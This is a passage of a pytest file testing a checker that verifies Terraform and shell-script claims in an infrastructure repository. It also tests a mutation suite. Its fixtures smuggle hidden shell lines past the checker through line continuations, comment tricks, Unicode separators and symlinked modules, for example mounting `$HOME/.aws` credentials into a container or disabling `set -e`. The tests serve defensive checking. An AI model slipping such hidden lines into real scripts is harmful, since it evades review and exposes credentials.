    assert len(bodies) == 1 and "b = 2" in bodies[0], bodies
    # A comment inside an interpolation is blanked, so its text reads as nothing.
    live = mod._without_hcl_comments('sid = "D${"" /*\nactions = ["s3:*"]\n*/}"\nkeep = 1\n')
    assert "s3:*" not in live and "keep = 1" in live and live.count("\n") == 4, live
    live = mod._without_hcl_comments('sid = "${1 # actions = ["s3:*"]\n}"\nkeep = 1\n')
    assert "s3:*" not in live and "keep = 1" in live, live
    # A heredoc the scanner cannot end where terraform does is refused: a
    # body holding code, a tag that is not ASCII or holds another character.
    for text in ('x = <<EOT\n${\nEOT\n}\n/*\nEOT\n', 'x = <<EOT\n%{ if a }\nEOT\n',
                 'x = <<EOT\n%${\nEOT\n}\n/*\nEOT\n', 'x = <<EOT\n$%{ if a }\nEOT\n',
                 'x = <<\u00c9OT\nb\n\u00c9OT\n', 'x = <<Ea\u0301X\nb\nEa\u0301X\n'):
        with pytest.raises(ValueError, match="heredoc"):
            mod._without_hcl_comments(text)
    assert "keep" in mod._without_hcl_comments('x = <<EOT\n$${ok} %%{ok}\nEOT\nkeep = 1\n')
    # The closing marker is found as HCL finds it: \x1c is not white space there.
    live = mod._without_hcl_comments('x = <<EOT\n\x1cEOT\n/*\nEOT\nkeep = 1\n# */\n')
    assert "keep = 1" in live, live
    # A description heredoc whose tag holds a hyphen is skipped by the default reader.
    mod._OVERRIDES["terraform/variables.tf"] = (
        'variable "v" {\n  description = <<-EOT-X\n    default = true\n  EOT-X\n'
        '  default = false\n}\n')
    try:
        assert mod._default_of("v") == "false"
    finally:
        mod._OVERRIDES.clear()


def test_every_hcl_block_reader_is_handed_comment_blanked_text():
    """No predicate hands an HCL block reader the raw text of a file: a
    commented-out copy of a block or an argument would decide it."""
    mod = _load_script("check_infra_claims")
    tree = ast.parse(_capability_scan.read_as_python_does(pathlib.Path(mod.__file__)))
    readers = {"_hcl_blocks", "_block", "_inner_blocks", "_locals_bodies"}
    raw = []
    for fn in ast.walk(tree):
        if not isinstance(fn, ast.FunctionDef) or fn.name in readers | {"_tf", "_variable"}:
            continue
        def holds_raw(expr, names):
            todo = [expr]
            while todo:
                x = todo.pop()
                if isinstance(x, ast.Call) and getattr(x.func, "id", "") == "_without_hcl_comments":
                    continue
                if (isinstance(x, ast.Call) and getattr(x.func, "id", "") == "_text") \
                        or (isinstance(x, ast.Name) and x.id in names):
                    return True
                todo.extend(ast.iter_child_nodes(x))
            return False

        texts, grew = set(), True
        while grew:
            grew = False
            for n in ast.walk(fn):
                pairs = ([(t, n.value) for t in n.targets] if isinstance(n, ast.Assign)
                         else [(n.target, n.value)] if isinstance(n, (ast.AnnAssign, ast.NamedExpr,
                                                                     ast.AugAssign)) and n.value
                         else [(n.target, n.iter)] if isinstance(n, (ast.For, ast.comprehension))
                         else [])
                for target, value in pairs:
                    if holds_raw(value, texts):
                        for t in ast.walk(target):
                            if isinstance(t, ast.Name) and t.id not in texts:
                                texts.add(t.id)
                                grew = True
        for n in ast.walk(fn):
            if (isinstance(n, ast.Call) and getattr(n.func, "id", "") in readers
                    and any(holds_raw(a, texts) for a in n.args + [k.value for k in n.keywords])):
                raw.append("%s:%d" % (fn.name, n.lineno))
    assert raw == [], raw
    # A reader is reached only by its own name.
    called = {id(c.func) for c in ast.walk(tree) if isinstance(c, ast.Call)}
    assert not [n.lineno for n in ast.walk(tree) if isinstance(n, ast.Name)
                and n.id in readers and id(n) not in called], "a block reader is taken as a value"


def test_a_heredoc_escape_is_read_left_to_right_as_hcl_reads_it():
    """An escape consumes three characters and a lone $ or % one, so the
    neighbors of an escape never join into a template opener."""
    mod = _load_script("check_infra_claims")
    for line in ("$$${{ literal", "%%%{{", "$${ literal }", "$$${x}", "%%{ x", "plain $ and %"):
        assert not mod._opens_a_template(line), line
        text = 'x = <<EOT\n%s\nEOT\n' % line
        assert mod._skip_heredoc(text, text.index("<<")) == text.index("\nEOT") + 4, line
    for line in ("${x}", "%{ if a }", "%${x}", "$%{x}", "a $$ ${x}"):
        assert mod._opens_a_template(line), line


def test_the_infrastructure_checker_reads_a_continued_shell_line_as_bash_does():
    """A code line ending in a backslash runs on into the next; a "#" there
    begins a comment when the text it continues ends at a word break and is
    code otherwise; a comment's backslash continues nothing; $'...' is a
    quote whose backslash escapes; a "#" right after the ")" that closes a
    substitution is part of the word, on one line or a continued one; and a
    quote that spans lines, a "#" that would begin a comment inside a
    substitution, or a heredoc is refused as unreadable. Each shell predicate
    refuses a line hidden in any of those ways."""
    mod = _load_script("check_infra_claims")
    assert mod._shell_code_lines("a \\\n#b; c\n# d \\\ne\n") == ["a ", "e", ""]
    assert mod._shell_code_lines("a\\ \\\n#b\n") == ["a\\ #b", ""]
    assert mod._shell_code_lines("run validate \\\n# \\\nrun plan\n") == ["run validate ", "run plan", ""]
    for spanning in ("x='\na # b'; docker run x\n", 'x="a \\\n # b" ; docker run x\n'):
        with pytest.raises(ValueError, match="a quote that spans lines"):
            mod._shell_code_lines(spanning)
    assert mod._shell_code_lines("x \\\\\n# y\n") == ["x \\\\", ""]
    hidden = 'echo "x"\\\n#y; source "$HERE/scripts/.shim.sh"\n'
    assert mod._shell_code_lines(': # note \\\nset +e\n') == [": ", "set +e", ""]
    assert mod._shell_code_lines('echo "a # b" \\\nc\n') == ['echo "a # b" c', ""]
    assert mod._shell_code_lines("echo 'a # b' \\\nc\n") == ["echo 'a # b' c", ""]
    assert mod.every_pin_carries_its_version_in_a_comment()
    assert mod._shell_code_lines("echo ${#x} \\\ny\n") == ["echo ${#x} y", ""]
    assert mod._shell_code_lines(": # v1 \\\nz\n", keep_trailing_comments=True) == [": # v1 \\", "z", ""]
    # A "#" begins a comment at the start of a command line and after a
    # blank or one of ;&|()<>, and nowhere else.
    for sep in " \t;&|()<>":
        assert mod._code_before_comment("a%s# b" % sep, True) == "a" + sep, repr(sep)
    for line in ("a#b", "a \\# b", "a\\\t# b", "a\\ # b", "a\\;# b", "'a # b'", '"a # b"'):
        assert mod._code_before_comment(line, True) == line, line
    for rel, holds, tail in (
            ("scripts/tf_check.sh", mod.the_terraform_check_runs_only_fmt_init_and_validate,
             "run validate \\\n# \\\nrun plan\n"),
            ("scripts/tf_check.sh", mod.the_terraform_check_runs_only_fmt_init_and_validate,
             ": a\\ # ; docker run --rm hashicorp/terraform plan\n"),
            ("scripts/tf_check.sh", mod.the_pinned_scripts_run_only_the_code_they_show,
             ": a\\ # ; source ./shim.sh\n"),
            ("scripts/security_scan.sh", mod.the_security_scan_tolerates_only_a_findings_exit,
             ": a\\ # ; false || true\n")):
        mod._OVERRIDES[rel] = mod._text(rel) + tail
        try:
            assert not holds(), (rel, tail)
        finally:
            mod._OVERRIDES.clear()
    assert mod._code_before_comment("# b", True) == ""
    assert mod._code_before_comment("# b", False) == "# b"
    for rel, holds in (("scripts/tf_check.sh", mod.the_terraform_check_runs_only_fmt_init_and_validate),
                       ("scripts/security_scan.sh", mod.the_security_scan_tolerates_only_a_findings_exit)):
        mod._OVERRIDES[rel] = mod._text(rel) + "x='\na # b'; docker run --rm -v \"$HOME/.aws:/root/.aws\" x\n"
        try:
            with pytest.raises(ValueError, match="a quote that spans lines"):
                holds()
        finally:
            mod._OVERRIDES.clear()
    assert mod._code_before_comment("x=$'a\\'b # c'; echo X # d", True) == "x=$'a\\'b # c'; echo X "
    for line in ('x="$(echo "a # b")"; echo X', "echo ${x:-a #b}; echo X", "echo `a #b`; echo X",
                 "x=$( (a) # b ); echo X"):
        with pytest.raises(ValueError, match="a comment inside a substitution"):
            mod._code_before_comment(line, True)
    for line in ("echo ${#x} # c", "a=$(b) # c", 'echo "$(a)" # c'):
        assert mod._code_before_comment(line, True) == line[:line.index(" # c") + 1], line
    for line in ("echo $(true)#x; echo RAN1", "x=$(true)#c; y", "echo <(true)#y; z",
                 "echo >(true)#y; z", "$(( 1 ))#c; z", "a=${b}#c; z"):
        assert mod._code_before_comment(line, True) == line, line
    assert mod._code_before_comment("(true)#c; z", True) == "(true)"
    assert mod._shell_code_lines("echo $(true)\\\n#x; echo RAN2\n") == ["echo $(true)#x; echo RAN2", ""]
    assert mod._shell_code_lines("x=$(a \\\n b)#c; z\n") == ["x=$(a  b)#c; z", ""]
    for line in ("cat <<EOF", "cat <<-EOF", "cat <<<x", "x=$(cat <<EOF"):
        with pytest.raises(ValueError, match="a heredoc"):
            mod._code_before_comment(line, True)
    assert mod._code_before_comment('echo "a << b" # c', True) == 'echo "a << b" '
    for line in ('x=$(echo ")")#; echo RAN', "echo $(case x in a) :;; esac)#c; echo RAN2"):
        with pytest.raises(ValueError, match="a substitution holding a quote or a case pattern"):
            mod._code_before_comment(line, True)
    assert mod._code_before_comment("x=$(echo ')')#c; z", True) == "x=$(echo ')')#c; z"
    assert mod._code_before_comment("x=$(mycase a)#c; z", True) == "x=$(mycase a)#c; z"
    mount = 'docker run --rm -v "$HOME/.aws:/root/.aws" x\n'
    for rel, holds, payload in (
            ("scripts/tf_check.sh", mod.the_terraform_check_runs_only_fmt_init_and_validate, mount),
            ("scripts/security_scan.sh", mod.the_security_scan_tolerates_only_a_findings_exit, "set +e\n")):
        for tail in ("x=$(true)#; ", "echo $(true)\\\n#; ", "echo <(true)#; "):
            mod._OVERRIDES[rel] = mod._text(rel) + tail + payload
            try:
                assert not holds(), (rel, tail)
            finally:
                mod._OVERRIDES.clear()
        for tail in ('x=$(echo ")")#; ', "echo $(case x in a) :;; esac)#c; "):
            mod._OVERRIDES[rel] = mod._text(rel) + tail + payload
            try:
                with pytest.raises(ValueError, match="a substitution holding a quote or a case pattern"):
                    holds()
            finally:
                mod._OVERRIDES.clear()
        mod._OVERRIDES[rel] = mod._text(rel) + "cat <<EOF\n# $(" + payload.strip() + ")\nEOF\n"
        try:
            with pytest.raises(ValueError, match="a heredoc"):
                holds()
        finally:
            mod._OVERRIDES.clear()
    mod._OVERRIDES["scripts/tf_check.sh"] = mod._text("scripts/tf_check.sh") + "x=$'a\\'b # c'; " + mount
    try:
        assert not mod.the_terraform_check_runs_only_fmt_init_and_validate()
    finally:
        mod._OVERRIDES.clear()
    for prefix in ('x="$(echo "a # b")"; ', "echo ${x:-a #b}; "):
        mod._OVERRIDES["scripts/tf_check.sh"] = mod._text("scripts/tf_check.sh") + prefix + mount
        try:
            with pytest.raises(ValueError, match="a comment inside a substitution"):
                mod.the_terraform_check_runs_only_fmt_init_and_validate()
        finally:
            mod._OVERRIDES.clear()
    rel = "scripts/tf_check.sh"
    env = '    -e TF_DATA_DIR=/tfdata \\\n'
    assert mod._text(rel).count(env) == 1
    for added in ('    -v "$HOME/.aws:/root/.aws:ro" \\\n', '    --network host \\\n'):
        mod._OVERRIDES[rel] = mod._text(rel).replace(env, env + added)
        try:
            assert not mod.the_terraform_check_runs_only_fmt_init_and_validate(), added
        finally:
            mod._OVERRIDES.clear()
    swallowed = 'echo "x"\\\n#y; false || true\n'
    for rel, predicate, tail in (
            ("scripts/tf_check.sh", mod.the_terraform_check_runs_only_fmt_init_and_validate, swallowed),
            ("scripts/tf_check.sh", mod.the_pinned_scripts_run_only_the_code_they_show, hidden),
            ("scripts/security_scan.sh", mod.the_pinned_scripts_run_only_the_code_they_show, hidden),
            ("scripts/security_scan.sh", mod.the_security_scan_tolerates_only_a_findings_exit, swallowed)):
        original = mod._text(rel)
        assert predicate(), predicate.__name__
        mod._OVERRIDES[rel] = original + tail
        try:
            assert not predicate(), (rel, predicate.__name__)
        finally:
            mod._OVERRIDES.pop(rel, None)
    for rel, predicate in (("scripts/tf_check.sh", mod.the_terraform_check_runs_only_fmt_init_and_validate),
                           ("scripts/security_scan.sh", mod.the_security_scan_tolerates_only_a_findings_exit)):
        original = mod._text(rel)
        for tail in (": # trailing note \\\nset +e\n", ": ; set +e\n", "true && set +e\n",
                     "shopt -u -o errexit\n", "set +o errexit\n", "if true; then set +e; fi\n"):
            mod._OVERRIDES[rel] = original + tail
            try:
                assert not predicate(), (rel, tail)
            finally:
                mod._OVERRIDES.pop(rel, None)
        mod._OVERRIDES[rel] = original + "echo 'set +e is not run here'\n"
        try:
            assert predicate(), (rel, "a quoted mention")
        finally:
            mod._OVERRIDES.pop(rel, None)


def test_the_infrastructure_checker_splits_lines_where_terraform_and_bash_do():
    """Terraform and bash end a line at "\\n" only; str.splitlines also ends
    one at U+2028, a form feed and \\x1c-\\x1e, so a reader using it reads
    another program. The checker never calls splitlines; a U+2028 in a
    description or a script line hides nothing; a heredoc ends only at its
    tag trimmed as HCL trims it, which keeps \\x1c-\\x1f; and a script line
    is a comment only when "#" follows spaces and tabs alone, as bash reads
    it."""
    mod = _load_script("check_infra_claims")
    tree = ast.parse(_capability_scan.read_as_python_does(pathlib.Path(mod.__file__)))
    assert not [n.lineno for n in ast.walk(tree)
                if isinstance(n, ast.Attribute) and n.attr == "splitlines"]
    rel = "terraform/variables.tf"
    original = mod._text(rel)
    line = "    measure. Defaults to false; a stack that leaves it on is misconfigured.\n"
    real = "  type        = bool\n  default     = false\n}"
    assert original.count(line) == 1 and original.count(real) == 1
    assert mod.overpermissive_role_is_off_by_default()
    mod._OVERRIDES[rel] = original.replace(
        line, line[:-1] + "\u2028EOT\u2028default = false\u2028<<ZZZ\n").replace(
        real, "  type        = bool\n  default     = true\n}")
    try:
        assert not mod.overpermissive_role_is_off_by_default()
    finally:
        mod._OVERRIDES.clear()
    mod._OVERRIDES[rel] = original.replace(
        line, line + "\x1cEOT\n  default     = false\n<<ZZZ\n").replace(
        real, "  type        = bool\n  default     = true\n}")
    try:
        assert not mod.overpermissive_role_is_off_by_default()
    finally:
        mod._OVERRIDES.clear()
    rel = "scripts/tf_check.sh"
    assert mod.the_pinned_scripts_run_only_the_code_they_show()
    for lead in ("true \u2028", "\x1c", "\xa0", "\u2028", "\x0b"):
        mod._OVERRIDES[rel] = mod._text(rel) + lead + "# ; source ./shim.sh\n"
        try:
            assert not mod.the_pinned_scripts_run_only_the_code_they_show(), repr(lead)
        finally:
            mod._OVERRIDES.clear()
    for rel, holds, added in (
            ("scripts/tf_check.sh", mod.the_terraform_check_runs_only_fmt_init_and_validate,
             "\x1c# ; docker run --rm hashicorp/terraform plan\n"),
            ("scripts/security_scan.sh", mod.the_security_scan_tolerates_only_a_findings_exit,
             "\x1c# ; false || true\n"),
            (".gitignore", mod.only_what_a_clone_can_rebuild_is_ignored, " #results\n")):
        assert holds(), rel
        mod._OVERRIDES[rel] = mod._text(rel) + added
        try:
            assert not holds(), rel
        finally:
            mod._OVERRIDES.clear()


def test_no_hcl_block_reader_is_handed_text_that_still_holds_a_comment(monkeypatch):
    """Run every infrastructure predicate, on the tree and on every declared
    falsifier, with the HCL block readers watched: none is handed text in
    which a comment is still live."""
    mod = _load_script("check_infra_claims")
    raw = set()

    def watching(name, real):
        def watched(body, *args, **kwargs):
            if isinstance(body, str) and mod._without_hcl_comments(body) != body:
                raw.add((name, body.strip().split("\n")[0][:80]))
            return real(body, *args, **kwargs)
        return watched
    monkeypatch.setattr(mod, "_hcl_blocks", watching("_hcl_blocks", mod._hcl_blocks))
    monkeypatch.setattr(mod, "_block", watching("_block", mod._block))
    monkeypatch.setattr(mod, "_inner_blocks", watching("_inner_blocks", mod._inner_blocks))
    monkeypatch.setattr(mod, "_locals_bodies", watching("_locals_bodies", mod._locals_bodies))
    for _, _, _, holds, _ in mod.INVARIANTS:
        holds()
    assert mod.falsify() == []
    assert raw == set(), sorted(raw)


def test_the_branching_backstop_reads_a_for_expression_split_across_lines():
    """A for-expression broken after `for` still marks its first line as one
    that branches."""
    mod = _load_script("check_infra_claims")
    assert mod.no_argument_in_the_stack_branches_or_compares_but_the_listed_ones()
    rel = "terraform/modules/storage/main.tf"
    original = mod._text(rel)
    anchor = 'resource "aws_s3_bucket" "artifacts" {'
    assert original.count(anchor) == 1
    mod._OVERRIDES[rel] = original.replace(
        anchor, 'locals {\n  w = [for\n    d in [7, 30] : d][0]\n}\n' + anchor)
    try:
        assert not mod.no_argument_in_the_stack_branches_or_compares_but_the_listed_ones()
    finally:
        mod._OVERRIDES.clear()
    # With a line separator in a string above it, the mark stays on the split
    # for-expression's first line.
    rel = "terraform/modules/identity/main.tf"
    original = mod._text(rel)
    name = '  name               = "${var.name}-loose"\n'
    assert original.count(name) == 1
    mod._OVERRIDES[rel] = ('variable "note" {\n  type    = string\n  default = "a\u2028b"\n}\n'
                           + original.replace(name, '  name               = [for\n'
                                              '    s in ["-loose"] : "${var.name}${s}"][0]\n'))
    try:
        assert not mod.no_argument_in_the_stack_branches_or_compares_but_the_listed_ones()
    finally:
        mod._OVERRIDES.clear()


def test_a_statement_effect_is_read_only_from_its_own_literal_argument():
    """An IAM statement's effect is its own `effect` line, a literal; no line
    is Allow; the text of a Deny anywhere else is refused and left unread."""
    mod = _load_script("check_infra_claims")
    assert mod._effect('statement {\n    effect = "Deny"\n    actions = []\n}') == "Deny"
    assert mod._effect('statement {\n    effect    = "Allow"\n}') == "Allow"
    assert mod._effect('statement {\n    actions = []\n}') == "Allow"
    for unreadable, why in (
            ('statement {\n    effect = lookup({ effect = "Deny" }, "none", "Allow")\n}',
             "not one literal argument"),
            ('statement {\n    sid = lookup({ effect = "Deny" }, "effect")\n}',
             "not one literal argument"),
            ('statement {\n    effect = "Deny"\n    effect = "Allow"\n}',
             "not one literal argument"),
            ('statement {\n    principals {\n      effect = "Deny"\n    }\n}',
             "inside a nested block")):
        with pytest.raises(ValueError, match=why):
            mod._effect(unreadable)
    doc = ('data "aws_iam_policy_document" "d" {\n  statement {\n'
           '    sid = replace(<<EOT\n    effect = "Deny"\nEOT\n    , "x", "")\n'
           '    actions = ["s3:GetObject"]\n  }\n}\n')
    with pytest.raises(ValueError, match="a heredoc inside a policy document"):
        mod._policy_statements(doc, 'data "aws_iam_policy_document" "d"')
    # A brace inside a quoted string opens and closes nothing: not in the
    # statement before its effect, not in a statement, not in a nested block,
    # and the statements are read only up to the document's own closing brace.
    assert mod._effect('statement {\n    sid = "{"\n    effect = "Deny"\n}') == "Deny"
    doc = ('data "aws_iam_policy_document" "d" {\n  statement {\n    sid = "a}"\n'
           '    actions = ["s3:GetObject"]\n  }\n}\n\nlocals {\n'
           '  x = { statement { effect = "Deny" } }\n}\n')
    statements = mod._policy_statements(doc, 'data "aws_iam_policy_document" "d"')
    assert len(statements) == 1 and "s3:GetObject" in statements[0], statements
    blocks = mod._inner_blocks('principals {\n  type = "}"\n  identifiers = ["*"]\n}\n',
                               "principals")
    assert len(blocks) == 1 and "identifiers" in blocks[0], blocks
    # "$${" and "%%{" are literal text; "%{" opens a directive, in which a
    # quote starts a nested string.
    doc = ('data "aws_iam_policy_document" "d" {\n  statement {\n'
           '    sid = replace("A$${", "$${", "")\n    effect = "Deny"\n  }\n\n'
           '  statement {\n    sid = replace("}B", "}", "")\n'
           '    actions = ["s3:GetObject"]\n  }\n}\n')
    statements = mod._policy_statements(doc, 'data "aws_iam_policy_document" "d"')
    assert len(statements) == 2 and "s3:GetObject" in statements[1], statements
    assert mod._string_braces_masked('"a%%{b" {') == '"a%%_b" {'
    masked = mod._string_braces_masked('"%{ if x == "{" }y%{ endif }" {')
    assert masked.count("{") == 1 and masked.endswith('" {'), masked


def test_a_module_behind_a_linked_directory_is_refused(tmp_path, monkeypatch):
    """A module source reached through a linked directory, here one pointing
    at a sibling whose name begins with "terraform", is code no predicate
    reads; the module predicate refuses it on a real tree on disk."""
    mod = _load_script("check_infra_claims")
    root = pathlib.Path(__file__).resolve().parent.parent
    for src in (root / "terraform").rglob("*.tf"):
        rel = src.relative_to(root)
        if ".terraform" in rel.parts:
            continue
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text(src.read_text())
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    assert mod.every_module_source_is_local_and_called_once()
    shared = tmp_path / "terraform_shared" / "nat"
    shared.mkdir(parents=True)
    (shared / "main.tf").write_text('resource "aws_nat_gateway" "extra" {}\n')
    (tmp_path / "terraform" / "mods").symlink_to(tmp_path / "terraform_shared")
    main = tmp_path / "terraform" / "main.tf"
    clean = main.read_text()
    main.write_text(clean + '\nmodule "extra" {\n  source = "./mods/nat"\n}\n')
    assert not mod.every_module_source_is_local_and_called_once()
    # A link that stays inside terraform/ is refused too: the source names a
    # path rglob does not walk, whatever it resolves to.
    (tmp_path / "terraform" / "linked").symlink_to(tmp_path / "terraform" / "modules")
    main.write_text(clean.replace('source   = "./modules/network"',
                                  'source   = "./linked/network"'))
    assert 'source   = "./linked/network"' in main.read_text()
    assert not mod.every_module_source_is_local_and_called_once()
    # A NESTED call through a link beside the calling module, with a decoy at
    # the path the same source would name from terraform/.
    main.write_text(clean)
    assert mod.every_module_source_is_local_and_called_once()
    network = tmp_path / "terraform" / "modules" / "network"
    (network / "ext").symlink_to(shared)
    (tmp_path / "terraform" / "ext").mkdir()
    (tmp_path / "terraform" / "ext" / "README.tf").write_text("# nothing\n")
    (network / "nested.tf").write_text('module "ext" {\n  source = "./ext"\n}\n')
    assert not mod.every_module_source_is_local_and_called_once()


def test_the_p6_verdict_needs_the_smallest_fleet_to_catch_less_than_the_largest():
    """Small fleets detect unreliably only if the smallest fleet misses
    trials the largest catches."""
    mod = _deriver()
    def cells(*alerts):
        return {n: {"alerts": a, "rate": a / 12}
                for n, a in zip((2, 4, 8, 16), alerts)}
    assert mod.p6_holds(cells(2, 2, 10, 12))
    assert not mod.p6_holds(cells(11, 6, 3, 0))
    assert not mod.p6_holds(cells(7, 7, 7, 7))
    assert not mod.p6_holds(cells(12, 12, 12, 12))


def test_the_deriver_exits_non_zero_when_results_disagree_with_their_rows(
        monkeypatch, capsys):
    """And main must consult that one too."""
    mod = _deriver()
    monkeypatch.setattr(mod, "load", _results_that_disagree(mod))
    with pytest.raises(SystemExit) as excinfo:
        mod.main()
    assert excinfo.value.code != 0, (
        "the deriver accepted a summary its own rows do not support")
    out = capsys.readouterr().out
    assert "DISAGREES WITH ITSELF" in out, (
        "it exited for some other reason, so this pins the wrong thing")
    # It must exit *here*, not somewhere later. With the `sys.exit(1)`
    # removed, `main()` runs on to the anchoring pass, which fails on the
    # doctored results and exits 1 of its own accord, so both assertions
    # above hold while the branch they name does nothing. A test satisfied by
    # a DIFFERENT exit pins that other exit.
    assert "NOT ANCHORED IN THE PROSE" not in out, (
        "the deriver carried on past the disagreement and exited at the "
        "anchoring pass instead, so this test is satisfied by an exit it does "
        "not name")


def test_the_sweep_refuses_a_dirty_tracked_test_file_and_not_a_dirty_readme(monkeypatch):
    """A dirty tracked test file is refused, and a dirty README is not.

    What "caught" MEANS is decided by the tests: caught is exactly "the named
    test failed", so a modified tracked test file is the one kind of edit that
    changes it. tree_is_clean() refuses it, along with a dirty mutation TARGET
    and any untracked .py.

    The two halves are asserted together. A check that refuses everything
    dirty would be disabled by the first person it inconvenienced, which is
    the reason the README case is allowed and is asserted here so it stays
    allowed. Refusing the test file while still passing the README is the
    behavior; either half alone is satisfied by a broken implementation.

    The porcelain output is supplied and not taken from git, because the
    real tree is dirty in ways that would let a no-op patch produce the
    refusal this asserts. The single-line detail below cannot come from this
    repository's actual `git status`, so a patch that failed to take effect
    fails the test instead of passing it by accident.
    """
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "mutation_suite_dirty", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "mutation_suite.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    class _Result:
        returncode = 0

        def __init__(self, out):
            self.stdout = out

    class _FakeSubprocess:
        """Only `run`, so anything else this function starts using is loud.

        It answers by subcommand. `tree_is_clean` asks git two questions
        (`rev-parse --show-prefix`, to learn where ROOT sits inside the
        repository, and then `status --porcelain`), and a fake that
        returned the porcelain text to both would tell the function it was
        in a subdirectory named by a status line.
        """

        def __init__(self, out):
            self._out = out

        def run(self, *a, **k):
            if "rev-parse" in a[0]:
                return _Result("")        # ROOT *is* the repository root
            return _Result(self._out)

    target = sorted({m["file"] for m in mod.MUTATIONS})[0]
    # A tracked test file that is NOT itself a mutation target, so the refusal
    # cannot be credited to the target rule that already existed.
    test_file = "tests/test_registry.py"
    assert test_file not in {m["file"] for m in mod.MUTATIONS}, (
        "%s became a mutation target, so this no longer tests the new rule"
        % test_file)

    monkeypatch.setattr(mod, "subprocess", _FakeSubprocess(" M %s\n" % test_file))
    clean, detail = mod.tree_is_clean()
    assert not clean, (
        "a modified tracked test file was accepted; the sweep would score "
        "'caught' against tests nobody has committed")
    assert detail.strip() == "M %s" % test_file, (
        "the refusal does not name the file it refused, detail was %r"
        % detail)

    monkeypatch.setattr(mod, "subprocess", _FakeSubprocess(" M README.md\n"))
    clean, detail = mod.tree_is_clean()
    assert clean, (
        "a dirty README was refused; that makes the suite unusable during "
        "ordinary work, which is how a check gets deleted: %r" % detail)

    monkeypatch.setattr(mod, "subprocess", _FakeSubprocess(" M %s\n" % target))
    clean, _ = mod.tree_is_clean()
    assert not clean, (
        "a dirty mutation target was accepted, so the rule that was "
        "already there has been broken by the new one")

    # The Path git quotes. A path that is not plain ASCII comes back as
    # `?? "tests/test_caf\303\251.py"`, which ends in `.py"`, so the
    # untracked-Python refusal, which tests endswith(".py"), must fire on
    # the one shape a person would use to smuggle a conftest past it.
    for quoted in ('?? "tests/test_caf\\303\\251.py"',
                   '?? "tests/w\\303\\251ird/"'):
        monkeypatch.setattr(mod, "subprocess", _FakeSubprocess(quoted + "\n"))
        clean, _ = mod.tree_is_clean()
        assert not clean, (
            "a quoted untracked path was accepted: %s -- an untracked "
            "file must not be able to decide what 'caught' means while "
            "this check looks away from it by construction" % quoted)


def test_every_mutation_names_a_target_that_exists_exactly_once():
    """The mutation suite is a gate whose own targets are checked.

    Each entry patches by literal string replacement. A target that no longer
    occurs makes the suite refuse to start, which is visible; a target that
    occurs twice would patch the first site only and measure something other
    than the entry describes, which is not.
    """
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "mutation_suite", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "mutation_suite.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    root = pathlib.Path(__file__).resolve().parent.parent
    assert mod.MUTATIONS, "no mutations are declared"
    for m in mod.MUTATIONS:
        body = (root / m["file"]).read_text()
        assert body.count(m["find"]) == 1, (
            "%s: target string occurs %d times in %s, not once"
            % (m.get("name", m["find"][:40]), body.count(m["find"]), m["file"]))
        assert m["replace"] != m["find"], (
            "%s: the replacement is the original, so the mutation is a no-op"
            % m.get("name", m["find"][:40]))


def test_the_infrastructure_harness_reports_each_falsifier_it_cannot_trust(monkeypatch, capsys):
    """falsify() reports a predicate blind to an edit, a falsifier whose text
    is gone, one whose text occurs twice, an invariant with no falsifier, a
    creation falsifier whose file exists and a predicate blind to a file
    appearing; and main() exits 1 when the harness reports anything, after
    its sentence about every claim being shown to fail."""
    mod = _infra_module()
    real_text = mod._text
    monkeypatch.setattr(mod, "_text", lambda rel: "one two two" if rel == "fake.txt" else real_text(rel))
    always = lambda: True  # noqa: E731
    for label, falsifiers, said in (
            ("blind", [("fake.txt", "one", "uno")], "is blind to that edit"),
            ("stale", [("fake.txt", "three", "x")], "is not in fake.txt any more"),
            ("ambiguous", [("fake.txt", "two", "x")], "occurs 2 times in fake.txt"),
            ("none", [], "declares no falsifier"),
            ("present", [("README.md", None, "x")], "declares README.md absent and it is present"),
            ("appearing", [("no_such_file.tf", None, "x")], "is blind to a file appearing")):
        monkeypatch.setattr(mod, "INVARIANTS", [(label, "README.md", "x", always, falsifiers)])
        problems = mod.falsify()
        assert len(problems) == 1 and said in problems[0], (label, problems)
    monkeypatch.setattr(mod, "INVARIANTS", [])
    monkeypatch.setattr(mod, "falsify", lambda: ["a predicate that cannot be shown to fail"])
    with pytest.raises(SystemExit) as stop:
        mod.main()
    assert stop.value.code == 1
    assert "PREDICATES THAT CANNOT BE SHOWN TO FAIL" in capsys.readouterr().out


def test_every_infrastructure_invariant_is_shown_to_fail():
    """The infra checker, and proof that no predicate is vacuous.

    A test that chooses the breaking edits itself measures the imagination of
    whoever wrote it, and certifies as non-vacuous any predicate blind to a
    dimension it did not think to try. So the falsifiers live beside the
    predicates and the checker's own harness applies them.

    This asserts the harness reports nothing, that every invariant declares
    at least one falsifier, and that two specific edits are among the
    declared ones: a condition operator inverted from deny to allow, and a
    seccomp profile set to Unconfined. Both are edits a presence check reads
    as safe, and naming them here keeps either from being dropped.
    """
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "check_infra", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "check_infra_claims.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    assert mod.INVARIANTS, "no invariants are declared"
    for name, where, promise, holds, falsifiers in mod.INVARIANTS:
        assert mod._flat(promise) in mod._flat(mod._text(where)), (
            "%s: the promise is not in %s any more" % (name, where))
        assert holds(), "%s: does not hold on this tree" % name
        assert falsifiers, "%s: declares no falsifier" % name

    assert mod.falsify() == [], (
        "a predicate cannot be shown to fail: %s" % mod.falsify())

    declared = {(rel, before) for _, _, _, _, fs in mod.INVARIANTS
                for rel, before, _ in fs}
    for rel, before in [
            ("terraform/modules/identity/main.tf",
             'test     = "ForAllValues:StringNotEquals"'),
            ("k8s/mlflow.yaml", "type: RuntimeDefault")]:
        assert (rel, before) in declared, (
            "%s in %s escaped this checker once and is no longer among the "
            "declared falsifiers" % (before, rel))


# --- the statistic the monitor is allowed to see ------------------------
def test_the_telemetry_separates_what_a_fleet_knows_from_what_it_cannot():
    """Two rates per window, and only one of them exists on a real fleet.

    `person_rate` divides by objects looked at, which the fleet counts for
    itself. `person_rate_oracle` divides by the people who were really there,
    which is a label. The state with content is a window where the two differ,
